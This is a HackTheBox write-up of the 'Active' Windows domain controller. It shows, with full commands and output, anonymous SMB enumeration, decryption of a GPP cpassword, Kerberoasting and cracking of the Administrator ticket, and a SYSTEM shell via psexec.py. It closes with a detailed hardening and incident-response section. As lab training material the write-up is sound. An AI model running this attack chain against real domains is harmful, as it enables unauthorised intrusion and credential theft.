---
layout: post
title: HTB Active WriteUp
date: 2027-01-02
categories:
- HackTheBox
- HackTheBox-Windows
tags:
- Windows-Server-2008-R2
- Active-Directory
- SMB
- Null-Session
- GPP
- MS14-025
- AS-REP-Roasting
- Kerberoasting
- TGS-REP
- John-the-Ripper
- Impacket
- PSExec
- Privilege-Escalation
- Blue-Team
media_subpath: /assets/img/Active
---
![Desktop View](Active.png){: w="400"  h="400" }

# Active Skills

**Active CTF** is an Easy Windows Active Directory machine where we will use the following skills:

- **Active Directory & SMB Share Enumeration (`nmap`, `netexec`, `smbclient`, `smbmap`)**
- **Abusing Anonymous Null Sessions & Exposed `SYSVOL` Copies (`Replication`)**
- **Decrypting Group Policy Preferences Credentials (`Groups.xml` / `cpassword` / `gpp-decrypt`)**
- **Testing for AS-REP Roasting (`GetNPUsers.py`)**
- **Kerberoasting & Offline TGS Hash Cracking (`GetUserSPNs.py`, `john`)**
- **Remote Code Execution as `SYSTEM` via `psexec.py` (`ADMIN$`)**
- **AD Hardening, `MS14-025`, Kerberos AES Enforcement & Incident Response (Blue Team)**

---
## IP Address Enumeration

Using the usual `nmap` scan I've discovered ports **53, 88, 135, 139, 389, 445, 464, 593, 636, 3268, 3269, 5722, 9389, 47001, 49152, 49153, 49154, 49155, 49157, 49158, 49165, 49166, 49168**:

```perl
❯ nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.10.43 -oG allPorts
Nmap scan report for 10.129.10.43
Host is up, received user-set (0.0086s latency).
Scanned at 2027-01-02 04:38:42 CET for 13s
Not shown: 63579 closed tcp ports (reset), 1933 filtered tcp ports (no-response)
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT      STATE SERVICE          REASON
53/tcp    open  domain           syn-ack ttl 127
88/tcp    open  kerberos-sec     syn-ack ttl 127
135/tcp   open  msrpc            syn-ack ttl 127
139/tcp   open  netbios-ssn      syn-ack ttl 127
389/tcp   open  ldap             syn-ack ttl 127
445/tcp   open  microsoft-ds     syn-ack ttl 127
464/tcp   open  kpasswd5         syn-ack ttl 127
593/tcp   open  http-rpc-epmap   syn-ack ttl 127
636/tcp   open  ldapssl          syn-ack ttl 127
3268/tcp  open  globalcatLDAP    syn-ack ttl 127
3269/tcp  open  globalcatLDAPssl syn-ack ttl 127
5722/tcp  open  msdfsr           syn-ack ttl 127
9389/tcp  open  adws             syn-ack ttl 127
47001/tcp open  winrm            syn-ack ttl 127
49152/tcp open  unknown          syn-ack ttl 127
49153/tcp open  unknown          syn-ack ttl 127
49154/tcp open  unknown          syn-ack ttl 127
49155/tcp open  unknown          syn-ack ttl 127
49157/tcp open  unknown          syn-ack ttl 127
49158/tcp open  unknown          syn-ack ttl 127
49165/tcp open  unknown          syn-ack ttl 127
49166/tcp open  unknown          syn-ack ttl 127
49168/tcp open  unknown          syn-ack ttl 127
```

Then I launched a basic group of scripts to seek more info from the open ports:

```java
❯ nmap -sCV -p53,88,135,139,389,445,464,593,636,3268,3269,5722,9389,47001,49152,49153,49154,49155,49157,49158,49165,49166,49168 10.129.10.43 -oN targeted
Nmap scan report for 10.129.10.43
Host is up (0.013s latency).

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Microsoft DNS 6.1.7601 (1DB15D39) (Windows Server 2008 R2 SP1)
| dns-nsid: 
|_  bind.version: Microsoft DNS 6.1.7601 (1DB15D39)
88/tcp    open  tcpwrapped
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: active.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: active.htb, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5722/tcp  open  msrpc         Microsoft Windows RPC
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
49152/tcp open  msrpc         Microsoft Windows RPC
49153/tcp open  msrpc         Microsoft Windows RPC
49154/tcp open  msrpc         Microsoft Windows RPC
49155/tcp open  msrpc         Microsoft Windows RPC
49157/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49158/tcp open  msrpc         Microsoft Windows RPC
49165/tcp open  msrpc         Microsoft Windows RPC
49166/tcp open  msrpc         Microsoft Windows RPC
49168/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows_server_2008:r2:sp1, cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   2.1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2027-01-02T03:43:33
|_  start_date: 2027-01-02T03:35:41
```

So we have to check the following ports & services:

- **Port 53 -->  Microsoft DNS 6.1.7601 (1DB15D39) (Windows Server 2008 R2 SP1)**
- **Port 88 --> Kerberos**
- **Port 135 -->  Microsoft Windows RPC**
- **Port 389 -->  Microsoft Windows Active Directory LDAP (Domain: active.htb, Site: Default-First-Site-Name)**
- **Port 445 -->  SMB**

Let's see what we can find on port **445**

---

## Adding the domain **active.htb** to `/etc/hosts`

Before starting, let's add the domain to our `/etc/hosts`, the **ldap** service leaked the **domain name**: **active.htb**

1. Adding the **domain** to `/etc/hosts`

```bash
❯ echo "10.129.10.43 active.htb" >> /etc/hosts
```

2. Testing using `ping`

```bash
❯ ping -c 1 active.htb
PING active.htb (10.129.10.43) 56(84) bytes of data.
64 bytes from active.htb (10.129.10.43): icmp_seq=1 ttl=127 time=7.62 ms

--- active.htb ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 7.615/7.615/7.615/0.000 ms
```

---
## Port 445 Enumeration

Let's check what we are facing using `netexec`

```bash
❯ netexec smb 10.129.10.43
SMB         10.129.10.43    445    DC               [*] Windows 7 / Server 2008 R2 Build 7601 x64 (name:DC) (domain:active.htb) (signing:True) (SMBv1:None) (Null Auth:True)
```

We are facing a signed **Windows Server 2008**, so let's check if we can access any resources through a **null session**

{:start="1"}
1. Checking if a **null session** is permitted

```bash
❯ smbclient -L 10.129.10.43 -N
Anonymous login successful

	Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	C$              Disk      Default share
	IPC$            IPC       Remote IPC
	NETLOGON        Disk      Logon server share 
	Replication     Disk      
	SYSVOL          Disk      Logon server share 
	Users           Disk      
```

- A few shares found, let's see if we have read permission on any **share**

{:start="2"}
2. Checking permissions using `smbmap`

```bash

❯ smbmap -H 10.129.10.43

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB                                                                                                  
[*] Established 1 SMB connections(s) and 1 authenticated session(s)                                                      
                                                                                                                             
[+] IP: 10.129.10.43:445	Name: active.htb          	Status: Authenticated
	Disk                                                  	Permissions	Comment
	----                                                  	-----------	-------
	ADMIN$                                            	NO ACCESS	Remote Admin
	C$                                                	NO ACCESS	Default share
	IPC$                                              	NO ACCESS	Remote IPC
	NETLOGON                                          	NO ACCESS	Logon server share 
	Replication                                       	READ ONLY	
	SYSVOL                                            	NO ACCESS	Logon server share 
	Users                                             	NO ACCESS	
[*] Closed 1 connections                                                                          
```

- We can only access the directory named `Replication`. Let's download its content

{:start="3"}
3. Downloading a whole **share** using `smbclient`

```bash
❯ smbclient \\\\10.129.10.43\\Replication -N
Anonymous login successful
Try "help" to get a list of possible commands.
smb: \> mask ""
smb: \> recurse ON
smb: \> prompt OFF
smb: \> mget *
getting file \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\GPT.INI of size 23 as active.htb/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/GPT.INI (0,7 KiloBytes/sec) (average 0,7 KiloBytes/sec)
getting file \active.htb\Policies\{6AC1786C-016F-11D2-945F-00C04fB984F9}\GPT.INI of size 22 as active.htb/Policies/{6AC1786C-016F-11D2-945F-00C04fB984F9}/GPT.INI (0,7 KiloBytes/sec) (average 0,7 KiloBytes/sec)
getting file \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\Group Policy\GPE.INI of size 119 as active.htb/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/Group Policy/GPE.INI (3,9 KiloBytes/sec) (average 1,8 KiloBytes/sec)
getting file \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Registry.pol of size 2788 as active.htb/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/MACHINE/Registry.pol (34,9 KiloBytes/sec) (average 17,3 KiloBytes/sec)
getting file \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Preferences\Groups\Groups.xml of size 533 as active.htb/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/MACHINE/Preferences/Groups/Groups.xml (17,4 KiloBytes/sec) (average 17,3 KiloBytes/sec)
getting file \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Microsoft\Windows NT\SecEdit\GptTmpl.inf of size 1098 as active.htb/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/MACHINE/Microsoft/Windows NT/SecEdit/GptTmpl.inf (34,6 KiloBytes/sec) (average 19,6 KiloBytes/sec)
getting file \active.htb\Policies\{6AC1786C-016F-11D2-945F-00C04fB984F9}\MACHINE\Microsoft\Windows NT\SecEdit\GptTmpl.inf of size 3722 as active.htb/Policies/{6AC1786C-016F-11D2-945F-00C04fB984F9}/MACHINE/Microsoft/Windows NT/SecEdit/GptTmpl.inf (47,8 KiloBytes/sec) (average 26,7 KiloBytes/sec)
smb: \> exit
```

{:start="4"}
4. Identifying the content of the **share**

Checking the **content structure**, seems like a copy of the **share** `SYSVOL`

```bash
❯ ll
drwxr-xr-x root root  70 B Sat Jan  2 05:11:00 2027  DfsrPrivate
drwxr-xr-x root root 152 B Sat Jan  2 05:11:00 2027  Policies
drwxr-xr-x root root   0 B Sat Jan  2 05:11:00 2027  scripts
```

- Depending on the environment, the `SYSVOL` share can contain an XML file named `Groups.xml`, which may store **GPP-encrypted** credentials (`cpassword`).

{:start="5"}
5. Finding `Groups.xml` and reading its content

We can use `find` to filter by file names with the parameter `-name`

```bash
❯ find . -name Groups.xml
./Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/MACHINE/Preferences/Groups/Groups.xml
```

Let's check the content of `Groups.xml`

```bash
❯ catn ./Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/MACHINE/Preferences/Groups/Groups.xml
<?xml version="1.0" encoding="utf-8"?>
<Groups clsid="{3125E937-EB16-4b4c-9934-544FC6D24D26}"><User clsid="{DF5F1855-51E5-4d24-8B1A-D9BDE98BA1D1}" name="active.htb\SVC_TGS" image="2" changed="2018-07-18 20:46:06" uid="{EF57DA28-5F69-4530-A59E-AAB58578219D}"><Properties action="U" newName="" fullName="" description="" cpassword="edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ" changeLogon="0" noChange="1" neverExpires="1" acctDisabled="0" userName="active.htb\SVC_TGS"/></User>
</Groups>
```

We got an **username** and an encrypted **`cpassword`**: 

- **Username** --> SVC_TGS
- **`cpassword`** --> edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ

{:start="6"}
6. Decrypting the **cpassword** and testing the **credentials**

> In 2012 **Microsoft** published the AES key used to encrypt Group Policy Preferences (GPP) cpassword values on MSDN.
{: .prompt-info }

- We can use `gpp-decrypt` to get the actual password

```bash
❯ gpp-decrypt "edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ"
GPPstillStandingStrong2k18
```

- Let's try the credentials using `netexec`

```bash
❯ netexec smb 10.129.10.43 -u "SVC_TGS" -p "GPPstillStandingStrong2k18"
SMB         10.129.10.43    445    DC               [*] Windows 7 / Server 2008 R2 Build 7601 x64 (name:DC) (domain:active.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.10.43    445    DC               [+] active.htb\SVC_TGS:GPPstillStandingStrong2k18 
```

- The **credentials** are valid

## Attempting an `AS-REP Roast Attack` (Failed)

- Since we do have a valid user, we can try an **AS-REP Roast attack** that in case of success will grant us an **encrypted AS-REP**

{:start="1"}
1. Trying to get a **TGT** for `SVC_TGS`

```bash
❯ GetNPUsers.py "active.htb/SVC_TGS" -no-pass
Impacket v0.9.24 - Copyright 2021 SecureAuth Corporation

[*] Getting TGT for SVC_TGS
[-] User SVC_TGS doesn't have UF_DONT_REQUIRE_PREAUTH set
```

{:start="2"}
2. Trying to get a list of users with UF_DONT_REQUIRE_PREAUTH set

```bash
❯ GetNPUsers.py "active.htb/SVC_TGS:GPPstillStandingStrong2k18"
Impacket v0.9.24 - Copyright 2021 SecureAuth Corporation

No entries found!
```
- No user has the `UF_DONT_REQUIRE_PREAUTH` flag set, so let's move to the next attack: **Kerberoasting**


## Attempting a `TGS-REP Roasting`

- Now that we hold valid domain credentials (`SVC_TGS`), we can query Active Directory for accounts with a Service Principal Name (**SPN**) registered, which makes them vulnerable to **Kerberoasting**.

{:start="1"}
1. Checking if it's vulnerable

```bash
❯ GetUserSPNs.py "active.htb/SVC_TGS:GPPstillStandingStrong2k18" -dc-ip 10.129.10.43
Impacket v0.9.24 - Copyright 2021 SecureAuth Corporation

ServicePrincipalName  Name           MemberOf                                                  PasswordLastSet             LastLogon                   Delegation 
--------------------  -------------  --------------------------------------------------------  --------------------------  --------------------------  ----------
active/CIFS:445       Administrator  CN=Group Policy Creator Owners,CN=Users,DC=active,DC=htb  2018-07-18 21:06:40.351723  2027-01-02 04:36:58.046971             
```

- Bingo, we just need to request the **encrypted TGS**.

{:start="2"}
2. Requesting the **TGS** ticket

```bash
❯ GetUserSPNs.py "active.htb/SVC_TGS:GPPstillStandingStrong2k18" -dc-ip 10.129.10.43 -request
Impacket v0.9.24 - Copyright 2021 SecureAuth Corporation

ServicePrincipalName  Name           MemberOf                                                  PasswordLastSet             LastLogon                   Delegation 
--------------------  -------------  --------------------------------------------------------  --------------------------  --------------------------  ----------
active/CIFS:445       Administrator  CN=Group Policy Creator Owners,CN=Users,DC=active,DC=htb  2018-07-18 21:06:40.351723  2027-01-02 04:36:58.046971             



$krb5tgs$23$*Administrator$ACTIVE.HTB$active.htb/Administrator*$c6e4f2bfbac80839ac2527c2bc1ac97d$c4ad62233ecdbbde08e45e79d48ad7d5cd0b37d39e7e56178030a7df0ca465aea00c1f011bc536091c471bd5fc536611b85453a69f3f7f1e97cd5f52e42edab981229c590d17785ff5db0b1d9e5779417ec972ab42dda8238c6386a3ca7b78d0e8dd691bd50913cd0d88b6efa2959fc8fa5b4cf5dd4446381c039a8e1eacf2989968a303f27d931e258acfe7bfcd51fd9469c894b903e8ea328f9b355ed86a21f2bbd6eae061a3cd569467b99183f8d24896f0fe5058503b01df2e847bc1dc0ed813d51bb88ef265d7d3807d66a3afeeac81dc603f4f60d91d3553373ada67cb3d79e8047f121b2cb3d572ebdb197bd8a18c8906d89b62cd37d400985088a03ae31c311dc10255a6b412263262a57a59cb27131e75b24c01a03a3353f400eb218e219a9277d5c750b1c3074c015322e3789a43561cb38993f94ac541c57063b932cf57c2945ada69907abb6ff11bfd2a01a88892ce173b8ec82e815d7903f2c54d5f3c564e10e4d1d8d9ef568e8c584febbbab680cc2c86f93b22dfbc187addc0e4a8fa71d1883a2dd22dff2762f0b56600224211c14e2f6b66843df6e050ef7129e81b8734e148e9d59d6295e465b723c75643ad0e43a8c0cb14c393e8820a561f4a921811c87fbc718dcea56523fdb49dc0ee278c60a013e0e231df4d9b9c87e82aff5c800afd8757419e2912c456b55b18e0363c0c61707b1256579cdc41654c879ebf8ed94d9f67337c13e79441b62014d7ca76e8fbf981085e6d5743a2eba7180d8475162e64e5c4a988e42d6541ae02cacd4510e906ce88b482394452e30d09a5155d713bf817873400e65e86ebb31b560ede81ec0583142ab6cc09324bee4ad96bee5bed4b122f8e9cc4f92cdc621fa10fc87e658787e74c0b02a4360a416e5a509b1aceaba99519520fea71f91487a8b3143cff6108976a16e1464d6e6fe812cdfed2a29f6880dc66fe86a030566b299bfcb0a10ec73c6c689a675e0ca9a78cd1077e26b092dd6ecaed17a3acc8ef3f73283437dd2c4b12b6ece655f893674126426291d6d30f4baf2954547914911a1541b30543156eab9814972935ac6ded6c012884335ffb9b4fa5181f1199fed11a9109e69d6f00dee21d1abc0789050c3d2b01a2fc9f345a69f3aa8967289fdc556c930ee022cd0fa5fb82c3564610dafbb9d03c659f2cd6c88fdd69a29b16834b7f7719c52b0cbaef268af24b8841e03d4df57f9106487a25ce4100ee7403146a3f66c86bad1
```

{:start="3"}
3. Copy the **hash** to a file

```bash
❯ echo '$krb5tgs$23$*Administrator$ACTIVE.HTB$active.htb/Administrator*$c6e4f2bfbac80839ac2527c2bc1ac97d$c4ad62233ecdbbde08e45e79d48ad7d5cd0b37d39e7e56178030a7df0ca465aea00c1f011bc536091c471bd5fc536611b85453a69f3f7f1e97cd5f52e42edab981229c590d17785ff5db0b1d9e5779417ec972ab42dda8238c6386a3ca7b78d0e8dd691bd50913cd0d88b6efa2959fc8fa5b4cf5dd4446381c039a8e1eacf2989968a303f27d931e258acfe7bfcd51fd9469c894b903e8ea328f9b355ed86a21f2bbd6eae061a3cd569467b99183f8d24896f0fe5058503b01df2e847bc1dc0ed813d51bb88ef265d7d3807d66a3afeeac81dc603f4f60d91d3553373ada67cb3d79e8047f121b2cb3d572ebdb197bd8a18c8906d89b62cd37d400985088a03ae31c311dc10255a6b412263262a57a59cb27131e75b24c01a03a3353f400eb218e219a9277d5c750b1c3074c015322e3789a43561cb38993f94ac541c57063b932cf57c2945ada69907abb6ff11bfd2a01a88892ce173b8ec82e815d7903f2c54d5f3c564e10e4d1d8d9ef568e8c584febbbab680cc2c86f93b22dfbc187addc0e4a8fa71d1883a2dd22dff2762f0b56600224211c14e2f6b66843df6e050ef7129e81b8734e148e9d59d6295e465b723c75643ad0e43a8c0cb14c393e8820a561f4a921811c87fbc718dcea56523fdb49dc0ee278c60a013e0e231df4d9b9c87e82aff5c800afd8757419e2912c456b55b18e0363c0c61707b1256579cdc41654c879ebf8ed94d9f67337c13e79441b62014d7ca76e8fbf981085e6d5743a2eba7180d8475162e64e5c4a988e42d6541ae02cacd4510e906ce88b482394452e30d09a5155d713bf817873400e65e86ebb31b560ede81ec0583142ab6cc09324bee4ad96bee5bed4b122f8e9cc4f92cdc621fa10fc87e658787e74c0b02a4360a416e5a509b1aceaba99519520fea71f91487a8b3143cff6108976a16e1464d6e6fe812cdfed2a29f6880dc66fe86a030566b299bfcb0a10ec73c6c689a675e0ca9a78cd1077e26b092dd6ecaed17a3acc8ef3f73283437dd2c4b12b6ece655f893674126426291d6d30f4baf2954547914911a1541b30543156eab9814972935ac6ded6c012884335ffb9b4fa5181f1199fed11a9109e69d6f00dee21d1abc0789050c3d2b01a2fc9f345a69f3aa8967289fdc556c930ee022cd0fa5fb82c3564610dafbb9d03c659f2cd6c88fdd69a29b16834b7f7719c52b0cbaef268af24b8841e03d4df57f9106487a25ce4100ee7403146a3f66c86bad1' > hash
```
{:start="4"}
4. Cracking the **TGS hash** with `john` using a **dictionary attack**

```bash
❯ john --wordlist=/usr/share/wordlists/rockyou.txt hash
Using default input encoding: UTF-8
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS etype 23 [MD4 HMAC-MD5 RC4])
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
Ticketmaster1968 (?)     
1g 0:00:00:03 DONE (2027-01-02 06:50) 0.2659g/s 2802Kp/s 2802Kc/s 2802KC/s Tiffani1432..Thrash1
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
```

- We got credentials for the user `Administrator`. Let's check them using `netexec`

{:start="5"}
5. Checking the validity of the credentials

```bash
❯ netexec smb 10.129.10.43 -u 'Administrator' -p 'Ticketmaster1968'
SMB         10.129.10.43    445    DC               [*] Windows 7 / Server 2008 R2 Build 7601 x64 (name:DC) (domain:active.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.10.43    445    DC               [+] active.htb\Administrator:Ticketmaster1968 (Pwn3d!)
```
- **Pwn3d**, credentials are valid. Let's now get a shell.

## Getting a shell using `psexec.py`

Since port **5985 (WinRM)** isn't open, let's get a shell using `psexec.py`

1. Getting shell using `psexec.py`

```bash
❯ psexec.py active.htb/Administrator:Ticketmaster1968@10.129.10.43 cmd.exe
Impacket v0.9.24 - Copyright 2021 SecureAuth Corporation

[*] Requesting shares on 10.129.10.43.....
[*] Found writable share ADMIN$
[*] Uploading file MrMxCAgo.exe
[*] Opening SVCManager on 10.129.10.43.....
[*] Creating service IIBK on 10.129.10.43.....
[*] Starting service IIBK.....
[!] Press help for extra shell commands
Microsoft Windows [Version 6.1.7601]
Copyright (c) 2009 Microsoft Corporation.  All rights reserved.

C:\Windows\system32> whoami                                                                                                                                                                                                                            nt authority\system
```

***Pwned!***

We can now read both **flags**:

```bash
C:\Windows\system32> type C:\Users\SVC_TGS\Desktop\user.txt
38948d*********************59fec

C:\Windows\system32>type C:\Users\Administrator\Desktop\root.txt
1cc765********************699598
```

---
## Remedying and Securing the Machine

In this section, we will clean up the service and binary created by `psexec.py` and patch every Active Directory misconfiguration that let us jump from an unauthenticated null session straight to `nt authority\system` on the Domain Controller.

### 1. Incident Response: Cleaning Up `psexec.py` Artifacts

When we executed `psexec.py`, Impacket uploaded a randomly named service binary (`MrMxCAgo.exe`) to the `ADMIN$` share (`C:\Windows\`) and registered a service named **`IIBK`** to run commands as `SYSTEM`.

{:start="1"}
1. Stop and delete the `IIBK` service, then remove the dropped executable from `C:\Windows\`:

```bash
C:\Windows\system32> sc stop IIBK
C:\Windows\system32> sc delete IIBK
C:\Windows\system32> del /F /Q C:\Windows\MrMxCAgo.exe
```

{:start="2"}
2. Verify the service no longer exists (`sc query IIBK`) and confirm the binary is gone (`dir C:\Windows\MrMxCAgo.exe`).

---

### 2. Removing the Exposed `Replication` Share & Blocking Null Sessions

Our initial foothold came from an anonymous **null session** that let us read the `Replication` share—an exposed copy of `SYSVOL` containing `Groups.xml`.

**Why was it vulnerable?**

Allowing unauthenticated SMB access (`Null Auth:True`) combined with overly permissive share ACLs exposes domain policy files to anyone on the network.

**How to fix it:**

{:start="1"}
1. Remove the unnecessary `Replication` share (or restrict its Share/NTFS permissions strictly to authorized administrators and computer accounts):

```bash
C:\Windows\system32> net share Replication /delete
```

{:start="2"}
2. Disable anonymous SMB enumeration and null sessions via registry / Group Policy (`secpol.msc` → *Local Policies → Security Options*):
   - Set **Network access: Do not allow anonymous enumeration of SAM accounts and shares** (`RestrictAnonymous`) to `1`.
   - Set **Network access: Restrict anonymous access to Named Pipes and Shares** to `Enabled`.

```bash
C:\Windows\system32> reg add "HKLM\SYSTEM\CurrentControlSet\Control\Lsa" /v restrictanonymous /t REG_DWORD /d 1 /f
C:\Windows\system32> reg add "HKLM\SYSTEM\CurrentControlSet\Control\Lsa" /v restrictanonymoussam /t REG_DWORD /d 1 /f
```

---

### 3. Remediating Group Policy Preferences (`MS14-025` / `cpassword`)

Inside `Groups.xml`, we recovered the `cpassword` for `active.htb\SVC_TGS` and decrypted it instantly with `gpp-decrypt` using Microsoft's publicly leaked AES key.

**Why was it vulnerable?**

Before `MS14-025`, Microsoft encrypted GPP passwords using a single static key published in MSDN documentation—meaning *any* user able to read `SYSVOL` (or a backup copy like `Replication`) can recover the plaintext password immediately.

**How to fix it:**

1. **Install `MS14-025`:** Blocks Group Policy Management from creating *new* GPP entries containing `cpassword` (note that it does **not** automatically remove old XML files).
2. **Delete legacy `Groups.xml` files** containing `cpassword` from both `SYSVOL` and any backup/replication shares.
3. **Rotate `SVC_TGS`'s password** immediately with a long, random password (or disable the account if it is unused):

```bash
C:\Windows\system32> net user SVC_TGS <NEW_LONG_RANDOM_PASSWORD> /domain
```

---

### 4. Mitigating Kerberoasting (`Administrator` SPN & Weak RC4 Encryption)

Once authenticated as `SVC_TGS`, we requested a `TGS` ticket for the **`Administrator`** account (which had the SPN `active/CIFS:445` registered) and cracked its **RC4-HMAC (`etype 23`)** hash offline in 3 seconds using `rockyou.txt`.

**Why was it vulnerable?**

Three mistakes stacked together:
1. A highly privileged account (**Domain `Administrator`**) had an SPN assigned to it.
2. It used a weak, dictionary-crackable password (`Ticketmaster1968`).
3. Kerberos issued an **RC4 (`etype 23`)** ticket, which is orders of magnitude faster to crack offline than **AES-256**.

**How to fix it:**

{:start="1"}
1. **Remove the unnecessary SPN** from the `Administrator` account:

```bash
C:\Windows\system32> setspn -D active/CIFS:445 Administrator
```
{:start="2"}
2. **Rotate the `Administrator` password** to a strong, unique passphrase (20+ random characters) and verify no other privileged accounts (`Domain Admins`, `Enterprise Admins`, `Group Policy Creator Owners`) carry SPNs.
3. **Enforce AES encryption for Kerberos:** In *Active Directory Users and Computers* (or via GPO → *Network security: Configure encryption types allowed for Kerberos*), enable **AES128** and **AES256** and phase out **RC4_HMAC_MD5**.
4. **Use dedicated service accounts:** Never run services under `Administrator`. On Server 2008 R2, consider standalone **Managed Service Accounts (MSAs)** (or migrate to a modern Server OS for **gMSAs**) so passwords rotate automatically at high complexity.

---

### 5. Hardening Administrative Shares (`ADMIN$`) & Legacy OS Migration

With the cracked `Administrator` credentials, `psexec.py` authenticated over SMB (`445/tcp`), wrote to `ADMIN$`, and created a remote service to gain `SYSTEM`.

1. **Restrict administrative access:** Apply tiered AD administration so Domain Admin credentials are only permitted on Domain Controllers and never exposed to lateral movement tooling; monitor Windows Security Event ID **`7045`** (new service installed) and **`4697`** alongside **`4769`** (Kerberos TGS requests using `etype 0x17` / RC4) for early detection.
2. **Firewall SMB (`445/tcp`):** Restrict inbound `445/tcp` on Domain Controllers strictly to required internal subnets and jump hosts.

> **Active** runs **Windows Server 2008 R2 SP1**, which reached standard End-of-Life in **January 2020** (with Extended Security Updates ending in **January 2023**). In production, prioritize migrating Domain Controllers to a supported Windows Server release alongside the configuration fixes above.
{: .prompt-warning }

---
---
## Final Thoughts

**Active** is one of the best introductory **Active Directory** machines on HackTheBox because it walks you through a realistic, multi-step AD attack chain without relying on a single exploit or CVE. Everything clicked through classic enumeration and credential hygiene failures: an anonymous null session exposed a copy of `SYSVOL`, a legacy GPP `Groups.xml` file handed over `SVC_TGS`, and querying SPNs revealed that `Administrator` itself was Kerberoastable with a weak **RC4** password found right inside `rockyou.txt`.

Even though **AS-REP Roasting** came up empty, checking for it kept the methodology disciplined before pivoting straight into **Kerberoasting** and getting `SYSTEM` via `psexec.py`.

From a Blue Team perspective, **Active** sums up the core pillars of AD defense: block anonymous SMB access, scrub legacy GPP `cpassword` files after patching `MS14-025`, never attach SPNs to privileged accounts, enforce **AES** over **RC4** with long random passwords, and monitor Event IDs `4769` and `7045` for suspicious Kerberos requests and remote service creation.

---

![Desktop View](ActivePwn.png)

---
**Thanks for reading! I'd appreciate it if you took a look at my other posts :)**